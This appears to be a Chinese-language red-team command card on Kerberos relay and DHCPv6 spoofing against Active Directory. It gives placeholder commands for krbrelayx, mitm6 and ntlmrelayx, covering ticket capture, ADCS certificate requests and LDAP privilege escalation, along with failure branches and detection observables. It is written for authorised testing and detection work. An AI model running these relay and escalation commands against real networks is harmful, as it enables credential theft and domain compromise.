# Kerberos 中继与 DHCPv6（R-LAT-17）

- 服务：Kerberos 认证中继、LDAP/LDAPS/SMB、DHCPv6/RA/DNS 诱导 ｜ 端口：88/tcp、88/udp、389/tcp、636/tcp、445/tcp、547/udp、53/udp ｜ 动作：配置 Kerberos 中继监听、触发 IPv6 DNS/认证、观察票据与 LDAP 绑定结果 ｜ 工具：`krbrelayx`、`mitm6`、`impacket-ntlmrelayx` ｜ 适用系统与版本：Kali GNU/Linux Rolling（krbrelayx、mitm6、Impacket 0.13.1） ｜ 前提：仅限明确授权的 AD 靶场；网络允许 IPv6/RA/DHCPv6；目标 SIP 允许 Kerberos 中继，且触发、监听与回滚已登记 ｜ 占位符：`<IFACE>`、`<DOMAIN>`、`<DC_IP>`、`<LISTENER_IPV6>`、`<RELAY_TARGET>`、`<TARGET_HOST>`、`<TARGET_DN>`、`<LOOT_DIR>`、`<TARGET_USER>`、`<TEMPLATE>`、`<ALTNAME>` ｜ 证据状态：文档核对

## Kerberos 中继监听与触发

`krbrelayx -t <TARGET_HOST> -l <LOOT_DIR> -f ccache`
条件：已确认 `<TARGET_HOST>` 是授权测试域控/服务主机、允许 Kerberos 认证中继，且需要保存票据时使用。
作用：`-t` 指定中继目标主机名，`-l` 指定票据与证据保存目录，`-f ccache` 输出 ccache；`-t` 应使用主机名形式，端口按工具默认或 `-t` 语法核对。

`krbrelayx -t <TARGET_HOST> --adcs --template <TEMPLATE> --altname <ALTNAME>`
条件：仅在授权 ADCS 靶场，已确认目标证书模板允许指定主体且明确验证 ADCS 中继路径时使用。
作用：`--adcs` 让 krbrelayx 把 Kerberos 中继结果用于证书申请，`--template` 与 `--altname` 指定模板和替代主体；申请证书属于状态变更，需准备吊销与清理。

`krbrelayx -t <TARGET_HOST> --escalate-user <TARGET_USER>`
条件：仅限授权域控且明确验证 LDAP 权限提升分支时使用。
作用：`--escalate-user` 尝试通过中继修改 `<TARGET_USER>` 的目录权限；若 LDAP 签名/通道绑定或权限限制生效，应记录失败并停止。

`mitm6 -i <IFACE> -d <DOMAIN> -r <RELAY_TARGET>`
条件：授权网段允许攻击者发送 RA/DHCPv6/DNS，且已指定 `<RELAY_TARGET>` 作为认证中继目标时使用。
作用：`-i` 指定接口，`-d` 仅过滤 `<DOMAIN>` 的 DNS 查询，`-r` 指定伪 DNS 主机名/中继目标以诱发目标向攻击者发起认证。

`mitm6 -i <IFACE> -d <DOMAIN> -6 <LISTENER_IPV6> -r <RELAY_TARGET>`
条件：已明确本机 IPv6 link-local 监听地址并获准发送 DHCPv6/RA 时使用。
作用：`-6` 指定发送数据包的 IPv6 地址，`-r` 仍指定中继目标，便于在多接口环境下固定监听源。

`impacket-ntlmrelayx -t ldaps://<DC_IP> -smb2support -of <LOOT_DIR>`
条件：仅当同一授权靶场同时验证 NTLM 中继分支、且目标 LDAP/LDAPS 允许中继时使用。
作用：`-t` 指定 LDAPS 目标、`-smb2support` 启用 SMB2 支持、`-of` 写出捕获的哈希/输出；若目标强制 LDAP 签名或通道绑定，会在绑定阶段失败。

判读：强制认证前置条件与工具族见 [强制认证工具族](强制认证工具族.md)，NTLM 中继对照见 [NTLM 中继](NTLM中继.md)，Responder 与 ntlmrelayx 基础用法见 [Responder](../../../../../身份权限/凭据获取与身份攻击/命令卡/身份命令卡/Responder.md) 和 [ntlmrelayx](../../../../../身份权限/凭据获取与身份攻击/命令卡/身份命令卡/ntlmrelayx.md)。

## 预期输出与失败分支

- `mitm6` 输出 DHCPv6/RA 活动但无后续认证：网段未启用 IPv6、目标忽略 RA/DHCPv6，或 DNS 过滤/主机白名单未命中。
- `krbrelayx` 收到中继连接但票据保存为空：目标未回连、Kerberos 中继条件不满足（如目标要求 SMB 签名、SPN 不匹配或时钟偏差过大）。
- LDAP 返回 `Signing required`、`Strong authentication required` 或通道绑定错误：LDAP 签名/通道绑定/EPA 生效，不要把 TGT 保存成功等同于目录写入成功。
- `--adcs` 返回模板不允许、请求被拒绝或证书未签发：ADCS 模板权限/审批/CA 策略限制或 SLA 配置生效，应记录错误并停止。
- 网络接口、防火墙或 IPv6 被禁用：检查本机路由与授权网段策略；不要在未授权网络启动 RA/DHCPv6 服务。

## 对应检测观测

- 网络：异常 RA/DHCPv6 应答、IPv6 DNS 查询突增、目标向非域控地址发起 Kerberos/LDAP 认证、攻击者主机 88/389/636/445 监听流量。
- 域控：4768/4769/4770 Kerberos 请求、4771/4776 认证失败、4624/4625 网络登录、LDAP 绑定失败与 5136 对象变更；关注攻击者 IP 的 TGS 请求。
- Windows 终端：DNS 配置或 IPv6 路由变化、Kerberos 票据获取异常、`wpad`/`isatap` 等名称解析线索、TCP/IP 配置变化。
- 设备侧：DHCPv6 守卫/RA Guard、网络设备 DHCPv6 日志、WIDS/NDR 的 rogue DHCPv6 告警；结合 [横向检测映射](../../检测映射.md) 与 [Suricata 流量检测](../../../../../检测响应/Suricata流量检测/README.md)。

## 来源与许可

- 本机核对 Kali GNU/Linux Rolling 中 `krbrelayx -h`、`mitm6 --help` 与 Impacket 0.13.1 `ntlmrelayx.py -h`；未在真实 AD 网段执行 DHCPv6/中继。
- Kerberos 中继与 DHCPv6 机制参考 krbrelayx、mitm6 上游仓库说明及 Microsoft Kerberos/LDAP 认证加固文档；各工具按自身开源许可执行。
